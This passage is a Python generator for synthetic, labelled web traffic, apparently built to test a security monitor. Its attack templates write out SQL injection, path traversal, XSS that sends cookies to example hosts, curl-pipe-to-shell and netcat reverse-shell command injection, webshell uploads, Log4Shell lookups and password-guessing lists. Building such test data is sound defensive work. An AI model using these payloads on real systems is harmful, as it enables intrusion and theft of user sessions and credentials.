"""Scenario format and the generator for the siege scenario.

A scenario is a list of labelled events, one JSON object per line:

    {"id", "wave", "t", "truth", "record", "facts"}

`record` is what a monitor sitting beside the traffic would see of one request.
`facts` are counts that code has already made, so no model has to count:

    requests_from_source_10s  requests from this source in the 10 s up to and including this one
    failed_logins_60s         failed logins from this source in the 60 s before this request
    session_origin_changed    this session was first seen from another country
    site_requests_10s         requests from all sources in the same 10 s
    distinct_sources_10s      different sources in the same 10 s

The generator first builds the whole traffic stream of a round (a few thousand
requests, most of them never shown to a model), then counts the facts for the
judged events from that stream. Nothing in `facts` is set by hand.

The request texts are written by hand for this project. This is a demo set,
not a benchmark. Addresses come from the documentation ranges and hosts are
example.com, example.net and example.org only.

    uv run python -m recorder.scenario --seed 1 --out scenarios/siege-v1.jsonl
"""

from __future__ import annotations

import argparse
import base64
import json
import random
from bisect import bisect_right
from collections import Counter
from dataclasses import dataclass
from pathlib import Path
from typing import Callable
from urllib.parse import quote, urlencode

from recorder.kinds import ALL_LABELS

EVENT_KEYS = ("id", "wave", "t", "truth", "record", "facts")
RECORD_KEYS = ("method", "path", "query", "headers", "source_ip", "body")
FACT_KEYS = (
    "requests_from_source_10s",
    "failed_logins_60s",
    "session_origin_changed",
    "site_requests_10s",
    "distinct_sources_10s",
)

HOST = "shop.example.com"
WAVES = 5
WAVE_SECONDS = 20.0
WAVE_GAP_SECONDS = 4.0


# --- the format ---------------------------------------------------------------


@dataclass
class Event:
    id: str
    wave: int
    t: float
    truth: str
    record: dict
    facts: dict

    def to_json(self) -> dict:
        return {key: getattr(self, key) for key in EVENT_KEYS}

    @classmethod
    def from_json(cls, row: dict) -> "Event":
        if set(row) != set(EVENT_KEYS):
            raise ValueError(f"event needs exactly the fields {EVENT_KEYS}, got {sorted(row)}")
        if row["truth"] not in ALL_LABELS:
            raise ValueError(f"unknown label {row['truth']!r} in event {row['id']!r}")
        if set(row["record"]) != set(RECORD_KEYS) or set(row["facts"]) != set(FACT_KEYS):
            raise ValueError(f"event {row['id']!r} has the wrong record or facts fields")
        return cls(
            id=row["id"],
            wave=row["wave"],
            t=row["t"],
            truth=row["truth"],
            record={key: row["record"][key] for key in RECORD_KEYS},
            facts={key: row["facts"][key] for key in FACT_KEYS},
        )


def save_scenario(events: list[Event], path: str | Path) -> None:
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", encoding="utf-8", newline="\n") as fh:
        for event in events:
            fh.write(json.dumps(event.to_json()) + "\n")


def load_scenario(path: str | Path) -> list[Event]:
    events = []
    with Path(path).open(encoding="utf-8") as fh:
        for number, line in enumerate(fh, start=1):
            if not line.strip():
                continue
            try:
                events.append(Event.from_json(json.loads(line)))
            except (ValueError, KeyError, TypeError) as err:
                raise ValueError(f"{path}:{number}: {err}") from err
    return events


# --- the toy world ------------------------------------------------------------

# A made-up lookup from address block to country, standing in for the geo
# database a real edge would use. Each documentation /24 is cut into four /26s.
_GEO = {
    "192.0.2": ("DE", "AT", "NL", "CH"),
    "198.51.100": ("US", "CA", "GB", "IE"),
    "203.0.113": ("FR", "BR", "IN", "JP"),
}


def country_of(ip: str) -> str:
    prefix, _, last = ip.rpartition(".")
    return _GEO[prefix][int(last) // 64]


_HTML = "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
_JSON = "application/json"
_FORM = "application/x-www-form-urlencoded"

_BROWSERS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:143.0) Gecko/20100101 Firefox/143.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:143.0) Gecko/20100101 Firefox/143.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 19_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 16; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/49.0.2623.112 Safari/537.36",
)
_TOOLS = (
    "python-requests/2.32.3",
    "curl/8.9.1",
    "Go-http-client/1.1",
    "okhttp/4.12.0",
    "Wget/1.24.5",
    "Mozilla/5.0",
)
_APP = "ShopApp/5.4.1 (Android 16; okhttp/4.12.0)"

_SLUGS = (
    "enamel-mug-forest", "wool-blanket-grey", "canvas-tote-large", "oak-cutting-board",
    "linen-apron-rust", "brass-pour-over-kettle", "stoneware-bowl-set", "beeswax-candle-trio",
    "merino-socks-3pack", "cast-iron-skillet-26", "walnut-desk-tray", "ceramic-planter-small",
    "cotton-throw-ochre", "glass-carafe-1l", "leather-key-loop", "copper-measuring-cups",
    "bamboo-utensil-set", "felt-coasters-6", "steel-lunch-tin", "olive-wood-spoon",
)
_CATEGORIES = ("kitchen", "textiles", "candles", "desk", "garden", "gifts")
_POSTS = ("how-we-glaze", "care-for-cast-iron", "five-winter-teas", "packing-without-plastic")
_PEOPLE = (
    "mira.keller", "jonas.weiss", "ana.silva", "tom.becker", "li.wei", "sara.novak",
    "paul.martin", "ines.costa", "ole.hansen", "nora.adams", "emil.fischer", "ruth.cohen",
)
_MAIL = ("example.org", "example.net", "example.com")


def _email(r: random.Random) -> str:
    return f"{r.choice(_PEOPLE)}@{r.choice(_MAIL)}"


def _browser(r: random.Random) -> str:
    return r.choice(_BROWSERS)


def _sku(r: random.Random) -> str:
    return f"{r.choice(('KET', 'MUG', 'BLK', 'OAK', 'TIN'))}-{r.randint(1000, 1999)}"


def _enc(text: str, safe: str = "'()*,=-_.;:/") -> str:
    """Percent-encode a query value the way a tool does: spaces and quotes of the
    double kind are escaped, most punctuation is left readable."""
    return quote(text, safe=safe)


def _parts(method: str, path: str, query: str = "", body: str = "", session: bool | None = None, **headers) -> dict:
    """One request before it has a source. `session`: True = logged-in cookie,
    False = none, None = either. Header keywords use _ for -."""
    return {
        "method": method,
        "path": path,
        "query": query,
        "body": body,
        "session": session,
        "headers": {name.replace("_", "-"): value for name, value in headers.items() if value is not None},
    }


def _multipart(r: random.Random, field: str, filename: str, ctype: str, content: str) -> tuple[str, str]:
    boundary = f"----form{r.getrandbits(48):012x}"
    body = (
        f"--{boundary}\r\n"
        f'content-disposition: form-data; name="{field}"; filename="{filename}"\r\n'
        f"content-type: {ctype}\r\n\r\n{content}\r\n--{boundary}--\r\n"
    )
    return f"multipart/form-data; boundary={boundary}", body


# --- harmless visitors ----------------------------------------------------------
# Several of these are written to sit close to an attack: an apostrophe in a
# search, a tag in a review, a mistyped address that returns 404, a staff member
# in the back office, a developer with curl.


def _b_product(r):
    referer = r.choice((f"https://{HOST}/collections/{r.choice(_CATEGORIES)}", "https://search.example.net/", f"https://{HOST}/", None))
    return _parts("GET", f"/products/{r.choice(_SLUGS)}", user_agent=_browser(r), accept=_HTML, referer=referer)


def _b_collection(r):
    query = r.choice(("", "sort=newest", f"page={r.randint(2, 5)}", "sort=price_asc&in_stock=1"))
    return _parts("GET", f"/collections/{r.choice(_CATEGORIES)}", query, user_agent=_browser(r), accept=_HTML, referer=f"https://{HOST}/")


def _b_search(r):
    term = r.choice((
        "wool blanket", "men's merino socks", "kettle", "drop leaf table", "union jack tea towel",
        "select oak board", "gift under 20", "o'hara stoneware", "mug -- forest green",
        "salt & pepper", "candle 3-pack", "planter 12cm",
    ))
    return _parts("GET", "/search", urlencode({"q": term}), user_agent=_browser(r), accept=_HTML, referer=f"https://{HOST}/")


def _b_cart_add(r):
    body = urlencode({"product_id": r.randint(1001, 1099), "qty": r.choice((1, 1, 1, 2, 4))})
    return _parts("POST", "/cart/add", body=body, session=True, user_agent=_browser(r), accept=_HTML,
                  content_type=_FORM, referer=f"https://{HOST}/products/{r.choice(_SLUGS)}")


def _b_cart_view(r):
    return _parts("GET", "/cart", session=True, user_agent=_browser(r), accept=_HTML,
                  referer=f"https://{HOST}/products/{r.choice(_SLUGS)}")


def _b_checkout(r):
    body = urlencode({
        "shipping_method": r.choice(("standard", "pickup_point", "express")),
        "payment_method": r.choice(("saved_card", "invoice", "wallet")),
        "note": r.choice(("", "Please leave with the neighbour at no. 14", "Gift, no invoice in the box please")),
    })
    return _parts("POST", "/checkout/confirm", body=body, session=True, user_agent=_browser(r), accept=_HTML,
                  content_type=_FORM, referer=f"https://{HOST}/checkout")


def _b_orders(r):
    path = r.choice(("/account/orders", "/account/orders", f"/account/orders/{r.randint(48000, 48999)}", "/account/addresses"))
    return _parts("GET", path, session=True, user_agent=_browser(r), accept=_HTML, referer=f"https://{HOST}/account")


def _b_review(r):
    text = r.choice((
        "The script lettering on the lid is lovely <3 would buy again.",
        "Fits 5 > 4 of my old jars, so not quite universal, but sturdy.",
        "Arrived in two days; packaging was <b>excellent</b>.",
        "Colour is closer to grey than the photo shows. Still keeping it.",
        "Bought one for my mother's kitchen & one for mine.",
    ))
    body = json.dumps({"rating": r.randint(3, 5), "title": r.choice(("Solid", "Happy with it", "Good, not perfect")), "text": text})
    slug = r.choice(_SLUGS)
    return _parts("POST", f"/products/{slug}/reviews", body=body, session=True, user_agent=_browser(r), accept=_JSON,
                  content_type=_JSON, referer=f"https://{HOST}/products/{slug}")


def _b_api_list(r):
    query = urlencode({"category": r.choice(_CATEGORIES), "page": r.randint(1, 4), "limit": 24})
    if r.random() < 0.4:
        return _parts("GET", "/api/products", query, user_agent=_APP, accept=_JSON)
    return _parts("GET", "/api/products", query, user_agent=_browser(r), accept=_JSON,
                  x_requested_with="XMLHttpRequest", referer=f"https://{HOST}/collections/{r.choice(_CATEGORIES)}")


def _b_contact(r):
    message = r.choice((
        "I forgot my password and the reset link had expired. Could you send a new one?",
        "Can I still change the delivery address on order #48213?",
        "Do you ship to Austria? It's for my mother's birthday on the 9th.",
        "The invoice you sent shows the wrong VAT id; please correct and resend.",
        "Is the kettle OK on induction? The page says 'all hobs' but a review says no.",
    ))
    body = urlencode({"name": r.choice(_PEOPLE).replace(".", " ").title(), "email": _email(r), "message": message})
    return _parts("POST", "/contact", body=body, user_agent=_browser(r), accept=_HTML, content_type=_FORM,
                  referer=f"https://{HOST}/contact")


def _b_asset(r):
    path = r.choice(("/static/js/app.8f3a1c.js", "/static/css/site.5d02.css", "/favicon.ico",
                     "/static/img/hero-autumn.webp", "/static/fonts/inter-tight.woff2"))
    return _parts("GET", path, user_agent=_browser(r), accept="*/*", referer=f"https://{HOST}/")


def _b_crawler(r):
    ua = r.choice(("ExampleBot/2.0 (+https://crawler.example.org/bot)", "FeedFetcher/1.3 (+https://reader.example.net/fetch)"))
    return _parts("GET", r.choice(("/robots.txt", "/sitemap.xml", "/blog/feed.xml")), session=False, user_agent=ua, accept="*/*")


def _b_avatar(r):
    filename, ctype, kind = r.choice((
        ("holiday photo (2).jpg", "image/jpeg", "JPEG"),
        ("IMG_4471.HEIC", "image/heic", "HEIC"),
        ("me & the dog.png", "image/png", "PNG"),
        ("profile-final_v2.jpeg", "image/jpeg", "JPEG"),
    ))
    ctype_header, body = _multipart(r, "avatar", filename, ctype, f"[{r.randint(90, 900)} kB of {kind} image data]")
    return _parts("POST", "/account/avatar", body=body, session=True, user_agent=_browser(r), accept=_HTML,
                  content_type=ctype_header, referer=f"https://{HOST}/account/profile")


def _b_profile(r):
    who = r.choice(_PEOPLE)
    body = json.dumps({
        "display_name": who.split(".")[0].title() + " " + who.split(".")[1][0].upper() + ".",
        "website": r.choice((f"https://blog.example.org/~{who.split('.')[0]}", "https://pottery.example.net/", "")),
        "bio": r.choice(("Potter, hiker, tea > coffee.", "I cook; my partner washes up.", "")),
    })
    return _parts("PUT", "/account/profile", body=body, session=True, user_agent=_browser(r), accept=_JSON,
                  content_type=_JSON, referer=f"https://{HOST}/account/profile")


def _b_reset(r):
    return _parts("POST", "/account/password/reset", body=urlencode({"email": _email(r)}), session=False,
                  user_agent=_browser(r), accept=_HTML, content_type=_FORM, referer=f"https://{HOST}/login")


def _b_newsletter(r):
    query = urlencode({"utm_source": "newsletter", "utm_medium": "email", "utm_campaign": r.choice(("november-notes", "new-glazes", "back-in-stock"))})
    return _parts("GET", f"/products/{r.choice(_SLUGS)}", query, user_agent=_browser(r), accept=_HTML, referer="https://mail.example.org/")


def _b_page(r):
    path = r.choice((f"/blog/{r.choice(_POSTS)}", "/pages/returns", "/pages/shipping", "/docs/api", "/pages/about"))
    return _parts("GET", path, user_agent=_browser(r), accept=_HTML, referer=r.choice((f"https://{HOST}/", "https://search.example.net/", None)))


def _b_staff(r):
    path, query = r.choice((("/admin/orders", "status=open"), ("/admin/products/1042/edit", ""), ("/admin/reports/weekly", "")))
    return _parts("GET", path, query, session=True, user_agent=_browser(r), accept=_HTML, referer=f"https://{HOST}/admin/dashboard")


def _b_developer(r):
    path = r.choice((f"/api/products/{r.randint(1001, 1099)}", "/api/products", "/api/stock"))
    query = {"/api/products": "limit=5", "/api/stock": f"sku={_sku(r)}"}.get(path, "")
    return _parts("GET", path, query, session=False, user_agent=r.choice(("curl/8.9.1", "python-requests/2.32.3")), accept=_JSON)


def _b_login(r):
    password = r.choice(("tulip-harbor-41", "Blue!kettle7", "n0rthsea-walk", "correct-horse-9"))
    body = urlencode({"username": _email(r), "password": password, "remember": "on"})
    return _parts("POST", "/login", body=body, session=False, user_agent=_browser(r), accept=_HTML, content_type=_FORM,
                  referer=f"https://{HOST}/login")


def _b_wishlist(r):
    body = json.dumps({"product_id": r.randint(1001, 1099)})
    return _parts("POST", "/api/wishlist", body=body, session=True, user_agent=r.choice((_APP, _browser(r))), accept=_JSON, content_type=_JSON)


def _b_lost(r):
    path = r.choice(("/prodcuts/enamel-mug-forest", "/old-catalogue.html", "/collections/kitchn", "/apple-touch-icon-precomposed.png"))
    return _parts("GET", path, user_agent=_browser(r), accept=_HTML)


def _b_health(r):
    return _parts("GET", r.choice(("/health", "/status.json")), session=False,
                  user_agent="UptimeCheck/3.2 (+https://status.example.net/about)", accept="*/*")


# Drawn in order from a shuffled deck, so every shape turns up.
_BENIGN_DECK = (
    (_b_product, 4), (_b_search, 3), (_b_collection, 2), (_b_cart_add, 2), (_b_asset, 2), (_b_api_list, 2),
    (_b_cart_view, 1), (_b_checkout, 1), (_b_orders, 1), (_b_review, 1), (_b_contact, 1), (_b_crawler, 1),
    (_b_avatar, 1), (_b_profile, 1), (_b_reset, 1), (_b_newsletter, 1), (_b_page, 2), (_b_staff, 1),
    (_b_developer, 1), (_b_login, 1), (_b_wishlist, 1), (_b_lost, 1),
)
_ROAMING = (_b_product, _b_orders, _b_cart_view, _b_collection)


# --- festival: a sale ------------------------------------------------------------

_CAMPAIGNS = (
    {"slug": "black-friday", "utm": "bf-2026", "code": "FRIDAY20",
     "from": ("https://mail.example.org/", "https://social.example.net/p/8841", "https://deals.example.org/shops")},
    {"slug": "autumn-table", "utm": "autumn-table-mail", "code": "TABLE15",
     "from": ("https://mail.example.net/", "https://social.example.net/p/7702", "https://magazine.example.org/autumn-picks")},
)


def _f_landing(r, c):
    query = urlencode({"utm_source": "newsletter", "utm_medium": "email", "utm_campaign": c["utm"]})
    return _parts("GET", f"/collections/{c['slug']}", query, user_agent=_browser(r), accept=_HTML, referer=c["from"][0])


def _f_product(r, c):
    query = urlencode({"utm_source": r.choice(("social", "partner")), "utm_campaign": c["utm"]})
    return _parts("GET", f"/products/{r.choice(_SLUGS)}", query, session=True, user_agent=_browser(r), accept=_HTML,
                  referer=r.choice(c["from"][1:]))


def _f_cart_add(r, c):
    body = urlencode({"product_id": r.randint(1001, 1099), "qty": r.choice((1, 2, 3)), "coupon": c["code"]})
    return _parts("POST", "/cart/add", body=body, session=True, user_agent=_browser(r), accept=_HTML, content_type=_FORM,
                  referer=f"https://{HOST}/products/{r.choice(_SLUGS)}")


def _f_cart(r, c):
    return _parts("GET", "/cart", session=True, user_agent=_browser(r), accept=_HTML, referer=f"https://{HOST}/collections/{c['slug']}")


def _f_checkout(r, c):
    body = urlencode({"shipping_method": r.choice(("standard", "pickup_point")),
                      "payment_method": r.choice(("saved_card", "invoice", "wallet")), "promo_code": c["code"]})
    return _parts("POST", "/checkout/confirm", body=body, session=True, user_agent=_browser(r), accept=_HTML,
                  content_type=_FORM, referer=f"https://{HOST}/checkout")


def _f_stock(r, c):
    return _parts("GET", "/api/stock", f"sku={_sku(r)}", session=True, user_agent=_browser(r), accept=_JSON,
                  x_requested_with="XMLHttpRequest", referer=f"https://{HOST}/products/{r.choice(_SLUGS)}")


_FESTIVAL = (_f_landing, _f_product, _f_cart_add, _f_cart, _f_checkout, _f_stock)


# --- swarm: many sources, one costly endpoint, bare near-identical requests -----


def _sw_search(r, ua):
    letters = "".join(r.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(r.randint(6, 9)))
    return _parts("GET", "/search", f"q={letters}&sort=price_desc&page={r.randint(1, 900)}", session=False, user_agent=ua, accept="*/*")


def _sw_quote(r, ua):
    body = json.dumps({"postcode": "00000", "items": [{"sku": "KET-1001", "qty": 999}], "express": True})
    return _parts("POST", "/api/quote", body=body, session=False, user_agent=ua, accept="*/*", content_type=_JSON)


def _sw_export(r, ua):
    return _parts("GET", "/export/catalog.pdf", f"nocache={r.randint(10**8, 10**9)}", session=False, user_agent=ua, accept="*/*")


_SWARM = (_sw_search, _sw_quote, _sw_export)


# --- ram: one source, the same heavy request over and over -----------------------


def _ram_listing(r, i):
    return _parts("GET", "/api/products", f"limit=5000&offset={i * 5000}&expand=reviews,stock,related", session=False,
                  user_agent="Go-http-client/1.1", accept=_JSON)


def _ram_report(r, i):
    return _parts("GET", "/reports/sales.csv", f"from=2001-01-01&to=2026-11-27&group=day&n={i}", session=False,
                  user_agent="python-requests/2.32.3", accept="*/*")


def _ram_image(r, i):
    return _parts("GET", "/products/cast-iron-skillet-26/gallery/original.png", f"w=8000&h=8000&v={i}", session=False,
                  user_agent=_BROWSERS[0], accept="image/avif,image/webp,*/*", cache_control="no-cache", pragma="no-cache")


def _ram_filter(r, i):
    body = json.dumps({"text": "a", "filters": {"price": {"min": 0, "max": 999999}}, "facets": "all", "page_size": 2000, "page": i})
    return _parts("POST", "/search/advanced", body=body, session=False, user_agent="okhttp/4.12.0", accept=_JSON, content_type=_JSON)


_RAM = (_ram_listing, _ram_report, _ram_image, _ram_filter)


# --- scouts: one scanner asking for things that should not be there --------------

_SCANNERS = (
    ("Mozilla/5.0 (compatible; siteprobe/2.1)", (
        ("GET", "/.env", ""), ("GET", "/.git/config", ""), ("GET", "/config.php.bak", ""), ("GET", "/backup.sql", ""),
        ("GET", "/.aws/credentials", ""), ("GET", "/wp-config.php~", ""), ("GET", "/config/database.yml", ""),
        ("GET", "/.htpasswd", ""), ("GET", "/id_rsa", ""), ("GET", "/.DS_Store", ""), ("GET", "/docker-compose.yml", ""),
        ("GET", "/storage/logs/app.log", ""), ("GET", "/dump.tar.gz", ""), ("GET", "/.svn/entries", ""),
    )),
    (_BROWSERS[2], (
        ("GET", "/wp-login.php", ""), ("GET", "/phpmyadmin/", ""), ("GET", "/administrator/index.php", ""),
        ("GET", "/manager/html", ""), ("GET", "/admin.php", ""), ("GET", "/cpanel", ""), ("GET", "/webmail/", ""),
        ("GET", "/adminer.php", ""), ("GET", "/pma/", ""), ("GET", "/solr/admin/", ""), ("GET", "/jenkins/login", ""),
        ("GET", "/grafana/login", ""), ("GET", "/user/login", "destination=admin"), ("GET", "/backend/", ""),
    )),
    ("python-requests/2.32.3", (
        ("GET", "/actuator/env", ""), ("GET", "/server-status", ""), ("GET", "/debug/vars", ""),
        ("GET", "/api/swagger.json", ""), ("GET", "/v2/api-docs", ""), ("GET", "/graphql", "query=%7B__schema%7Btypes%7Bname%7D%7D%7D"),
        ("GET", "/api/v1/users/1", ""), ("GET", "/api/v1/users/2", ""), ("GET", "/metrics", ""), ("GET", "/phpinfo.php", ""),
        ("GET", "/console", ""), ("GET", "/api/internal/config", ""), ("GET", "/trace.axd", ""), ("GET", "/api/v1/users", "limit=1000"),
    )),
    ("curl/8.9.1", (
        ("OPTIONS", "/", ""), ("TRACE", "/", ""), ("PROPFIND", "/", ""), ("DEBUG", "/default.aspx", ""),
        ("GET", "/cgi-bin/test.cgi", ""), ("HEAD", "/old/", ""), ("GET", "/%2e%2e/%2e%2e/", ""), ("GET", "/does-not-exist-71c2", ""),
        ("GET", "/icons/README", ""), ("GET", "/WEB-INF/web.xml", ""), ("PUT", "/probe.txt", ""), ("GET", "/~root/", ""),
        ("GET", "/crossdomain.xml", ""), ("GET", "/server-info", ""),
    )),
)


# --- knights: guessing passwords -------------------------------------------------

_GUESSES = (
    "123456", "qwerty123", "letmein", "welcome1", "Summer2026!", "password1", "iloveyou", "dragon", "monkey123",
    "admin123", "changeme", "football7", "shop2026", "P@ssw0rd", "sunshine", "abc12345", "trustno1", "1q2w3e4r",
    "111111", "princess1", "Autumn2026", "zaq12wsx", "starwars", "master99", "hello123", "freedom1", "qazwsx",
)
_ACCOUNTS = tuple(f"{person}@{domain}" for person in _PEOPLE for domain in _MAIL)

# Each template gets the account under attack plus a guess and an account that
# this attacker has not tried yet: a guessing run does not repeat itself.


def _kn_one_account(r, target, guess, account):
    body = urlencode({"username": target, "password": guess})
    return _parts("POST", "/login", body=body, session=False, user_agent=_BROWSERS[3], accept=_HTML, content_type=_FORM,
                  referer=f"https://{HOST}/login")


def _kn_spray(r, target, guess, account):
    body = urlencode({"username": account, "password": r.choice(("Winter2026!", "Welcome1"))})
    return _parts("POST", "/login", body=body, session=False, user_agent="python-requests/2.32.3", accept="*/*", content_type=_FORM)


def _kn_token(r, target, guess, account):
    body = json.dumps({"grant_type": "password", "username": target.split("@")[0], "password": guess})
    return _parts("POST", "/api/auth/token", body=body, session=False, user_agent="okhttp/4.12.0", accept=_JSON, content_type=_JSON)


def _kn_basic(r, target, guess, account):
    pair = f"admin:{guess}".encode()
    return _parts("GET", "/admin/", session=False, user_agent="curl/8.9.1", accept="*/*",
                  authorization="Basic " + base64.b64encode(pair).decode())


_KNIGHTS = (_kn_one_account, _kn_spray, _kn_token, _kn_basic)


# --- ladder crew: injection into queries and paths -------------------------------


def _l_tautology(r):
    payload = r.choice(("kitchen' OR '1'='1", "gifts' OR 1=1-- -", "desk') OR ('a'='a"))
    return _parts("GET", "/products", "category=" + _enc(payload), user_agent=_browser(r), accept=_HTML)


def _l_union(r):
    columns, table = r.choice((("email,password_hash,NULL", "users"), ("NULL,card_last4,holder", "payment_methods"),
                               ("table_name,NULL,NULL", "information_schema.tables")))
    payload = f"{r.choice(('mug', 'x', 'tin'))}' UNION SELECT {columns} FROM {table}--"
    return _parts("GET", "/search", "q=" + _enc(payload), user_agent=r.choice((_browser(r), "sqlmap/1.8.4#stable")), accept="*/*")


def _l_login_bypass(r):
    body = urlencode({"username": r.choice(("admin'--", "' OR ''='", "administrator'/*")), "password": r.choice(("x", "a", ""))})
    return _parts("POST", "/login", body=body, session=False, user_agent=_browser(r), accept=_HTML, content_type=_FORM,
                  referer=f"https://{HOST}/login")


def _l_timing(r):
    order = r.randint(48000, 48999)
    path, query = r.choice((
        (f"/api/orders/{order}", "sort=" + _enc("created_at;SELECT pg_sleep(8)--")),
        ("/api/orders", "id=" + _enc(f"{order} AND 1=(SELECT 1 FROM pg_sleep(9))")),
        ("/api/orders", "id=" + _enc(f"{order}' AND SLEEP(7) AND 'q'='q")),
    ))
    return _parts("GET", path, query, session=True, user_agent=r.choice(("python-requests/2.32.3", _browser(r))), accept=_JSON)


def _l_traversal(r):
    path, query = r.choice((
        ("/download", "file=../../../../etc/passwd"),
        ("/download", "file=..%2f..%2f..%2f..%2fetc%2fshadow"),
        ("/invoices/view", "name=....//....//....//app/config/secrets.yml"),
        ("/static/..%252f..%252fapp/config/settings.py", ""),
    ))
    return _parts("GET", path, query, user_agent=r.choice((_browser(r), "curl/8.9.1")), accept="*/*")


def _l_operator(r):
    path, doc = r.choice((
        ("/api/login", {"username": {"$ne": None}, "password": {"$ne": None}}),
        ("/api/login", {"username": "admin", "password": {"$gt": ""}}),
        ("/api/products/search", {"filter": {"$where": "sleep(5000) || true"}}),
    ))
    return _parts("POST", path, body=json.dumps(doc), session=False, user_agent=r.choice((_browser(r), "Go-http-client/1.1")),
                  accept=_JSON, content_type=_JSON)


_LADDER = (_l_tautology, _l_union, _l_login_bypass, _l_timing, _l_traversal, _l_operator)


# --- archers: markup that runs in other visitors' browsers -----------------------


def _a_review(r):
    text = r.choice((
        "Love it <script>new Image().src='https://collect.example.net/c?k='+document.cookie</script>",
        "Five stars.<script src=//cdn.example.org/w.js></script>",
        "ok <ScRiPt>location='https://login.example.net/?s='+btoa(document.cookie)</sCrIpT>",
    ))
    slug = r.choice(_SLUGS)
    body = json.dumps({"rating": 5, "title": r.choice(("Great", "Nice", "Recommended")), "text": text})
    return _parts("POST", f"/products/{slug}/reviews", body=body, session=True, user_agent=_browser(r), accept=_JSON,
                  content_type=_JSON, referer=f"https://{HOST}/products/{slug}")


def _a_comment(r):
    comment = r.choice((
        "Nice read <img src=x onerror=\"fetch('//collect.example.net/'+localStorage.token)\">",
        "Thanks!<img/src/onerror=import('//cdn.example.org/m.js')>",
        "+1 <body onpageshow=navigator.sendBeacon('//collect.example.net/b',document.cookie)>",
    ))
    post = r.choice(_POSTS)
    body = urlencode({"author": r.choice(("Sam", "guest", "Dana R.")), "comment": comment})
    return _parts("POST", f"/blog/{post}/comments", body=body, user_agent=_browser(r), accept=_HTML, content_type=_FORM,
                  referer=f"https://{HOST}/blog/{post}")


def _a_profile(r):
    doc = r.choice((
        {"display_name": "\"><svg onload=fetch('//collect.example.net/p?'+document.cookie)>", "website": "", "bio": ""},
        {"display_name": "Jo", "website": "javascript:fetch('//collect.example.net/w?c='+document.cookie)", "bio": "hi"},
        {"display_name": "Kim", "website": "", "bio": "<details open ontoggle=eval(atob('ZmV0Y2goJy8vY29sbGVjdC5leGFtcGxlLm5ldC8nKQ=='))>"},
    ))
    return _parts("PUT", "/account/profile", body=json.dumps(doc), session=True, user_agent=_browser(r), accept=_JSON,
                  content_type=_JSON, referer=f"https://{HOST}/account/profile")


def _a_reflected(r):
    payload = r.choice((
        "\"><svg/onload=alert(document.domain)>",
        "</title><script>document.forms[0].action='https://login.example.net/p'</script>",
        "'-confirm(document.cookie)-'",
    ))
    return _parts("GET", "/search", "q=" + quote(payload, safe=""), user_agent=_browser(r), accept=_HTML,
                  referer=f"https://go.example.net/r/{r.choice(('x7Kq', 'b2Lm', 'Qp9d'))}")


def _a_ticket(r):
    message = r.choice((
        "Hi, where is my parcel? <iframe srcdoc=\"&lt;script&gt;parent.location='https://login.example.net/?next='+parent.location&lt;/script&gt;\"></iframe>",
        "See <a href=\"#\" onmouseover=\"this.href='https://login.example.net/?t='+document.cookie\">order details</a>",
        "[track my order](javascript:void(fetch('//collect.example.net/t',{method:'POST',body:document.cookie})))",
    ))
    body = json.dumps({"subject": r.choice(("Order question", "Delivery", "Invoice")), "message": message})
    return _parts("POST", "/support/tickets", body=body, session=True, user_agent=_browser(r), accept=_JSON, content_type=_JSON)


_ARCHERS = (_a_review, _a_comment, _a_profile, _a_reflected, _a_ticket)


# --- catapult: getting the server to run the visitor's commands -------------------


def _c_filename(r):
    filename = r.choice((
        "a.jpg;curl -s http://203.0.113.80/i.sh|sh;.jpg",
        "$(wget -qO- http://203.0.113.81/b|bash).png",
        "`id>/tmp/o`.gif",
    ))
    ctype, body = _multipart(r, "avatar", filename, "image/jpeg", "[3 kB of JPEG image data]")
    return _parts("POST", "/account/avatar", body=body, session=True, user_agent=r.choice((_browser(r), "python-requests/2.32.3")),
                  accept="*/*", content_type=ctype)


def _c_webshell(r):
    path, field, filename, content = r.choice((
        ("/account/avatar", "avatar", "invoice.php.jpg", "<?php system($_GET['c']); ?>"),
        ("/support/attachments", "file", "logo.phtml", "GIF89a;<?php echo shell_exec($_POST['x']); ?>"),
        ("/support/attachments", "file", "report.jsp", "<% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>"),
    ))
    ctype, body = _multipart(r, field, filename, "image/jpeg", content)
    return _parts("POST", path, body=body, session=True, user_agent=_browser(r), accept="*/*", content_type=ctype)


def _c_parameter(r):
    if r.random() < 0.34:
        body = json.dumps({"host": r.choice(("shop.example.com; uname -a", "shop.example.com && cat /etc/passwd"))})
        return _parts("POST", "/api/tools/ping", body=body, user_agent="curl/8.9.1", accept=_JSON, content_type=_JSON)
    tail = r.choice((";cat /etc/passwd", "|nc 203.0.113.82 4444 -e /bin/sh", "$(id)"))
    return _parts("GET", "/tools/thumbnail", "src=cover.png&size=" + _enc("200x200" + tail, safe="()$;|/"),
                  user_agent=r.choice((_browser(r), "Wget/1.24.5")), accept="*/*")


def _c_lookup(r):
    lookup = r.choice(("${jndi:ldap://203.0.113.90:1389/a}", "${jndi:dns://x.example.net/a}", "${${lower:j}ndi:rmi://203.0.113.91:1099/o}"))
    extra = r.choice(({"user_agent": lookup}, {"user_agent": _browser(r), "x_api_version": lookup}, {"user_agent": _browser(r), "referer": lookup}))
    return _parts("GET", f"/products/{r.choice(_SLUGS)}", accept=_HTML, **extra)


def _c_template(r):
    template = r.choice((
        "Hello {{ cycler.__init__.__globals__.os.popen('id').read() }}",
        "Dear ${T(java.lang.Runtime).getRuntime().exec('id')}",
        "Hi <%= `whoami` %>",
        "{{ ''.__class__.__mro__[1].__subclasses__() }}",
    ))
    body = json.dumps({"to": _email(r), "template": template})
